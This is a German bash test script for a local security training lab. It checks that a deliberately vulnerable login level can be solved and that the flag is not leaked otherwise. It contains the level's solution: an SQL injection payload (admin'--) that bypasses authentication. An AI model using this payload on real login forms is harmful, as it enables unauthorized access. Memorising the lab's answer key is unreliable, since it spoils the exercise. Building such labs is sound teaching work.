#!/usr/bin/env bash
# Prüft, dass die Lab-Level lösbar sind (die Lücken also wirklich existieren)
# und dass die Flags nicht ohne Lücke zu bekommen sind.
# ENTHÄLT DIE LÖSUNGEN – vor dem Spielen nicht lesen.
# Aufruf: tests/lab.sh [BASE_URL]   (Standard: http://127.0.0.1:8088)
set -u

BASE="${1:-http://127.0.0.1:8088}"
WORK="$(mktemp -d)"
command -v cygpath >/dev/null && WORK="$(cygpath -m "$WORK")"
trap 'rm -rf "$WORK"' EXIT
fails=0
ok()  { echo "  ok   $1"; }
bad() { echo "  FAIL $1"; fails=$((fails + 1)); }

for i in $(seq 1 30); do
    [ "$(curl -s -o /dev/null -w '%{http_code}' "$BASE/")" = 200 ] && break
    sleep 1
done
echo "Lab-Test gegen $BASE"

flag_of() { grep -o 'FLAG{[0-9a-f]*}' | head -1; }
submit()  { # jar level flag -> Antwortseite
    curl -s -b "$1" -c "$1" -d "level=$2" --data-urlencode "flag=$3" "$BASE/"
}

echo "Level 1"
J="$WORK/l1"
page=$(curl -s -b "$J" -c "$J" -d 'username=gast' -d 'password=gast' "$BASE/level1/")
if grep -q 'Eingeloggt als <strong>gast' <<<"$page" && [ -z "$(flag_of <<<"$page")" ]; then
    ok "Gast sieht keine Flag"; else bad "Gast-Login"; fi
page=$(curl -s -c "$J.x" -d 'username=admin' -d 'password=falsch' "$BASE/level1/")
if [ -z "$(flag_of <<<"$page")" ]; then ok "falsches Passwort liefert keine Flag"; else bad "Flag ohne Lücke"; fi
page=$(curl -s -c "$J.e" --data-urlencode "username='" -d 'password=x' "$BASE/level1/")
if grep -q 'Datenbankfehler' <<<"$page"; then ok "SQL-Fehler wird angezeigt (Hinweis)"; else bad "kein SQL-Fehler sichtbar"; fi

rm -f "$J"
page=$(curl -s -b "$J" -c "$J" --data-urlencode "username=admin'--" -d 'password=x' "$BASE/level1/")
flag=$(flag_of <<<"$page")
if [ -n "$flag" ]; then ok "SQL-Injection liefert die Flag"; else bad "Exploit funktioniert nicht"; fi

if grep -q 'stimmt nicht' <<<"$(submit "$J" 1 'FLAG{falsch}')"; then ok "falsche Flag abgelehnt"; else bad "falsche Flag akzeptiert"; fi
if grep -q 'Level 1 gelöst' <<<"$(submit "$J" 1 "$flag")"; then ok "richtige Flag akzeptiert"; else bad "richtige Flag abgelehnt"; fi
if grep -q 'class="badge">gelöst' <<<"$(curl -s -b "$J" "$BASE/")"; then ok "Fortschritt gespeichert"; else bad "Fortschritt fehlt"; fi

echo
if [ "$fails" -eq 0 ]; then echo "Alle Prüfungen bestanden."; else echo "$fails Prüfung(en) fehlgeschlagen."; fi
exit "$fails"
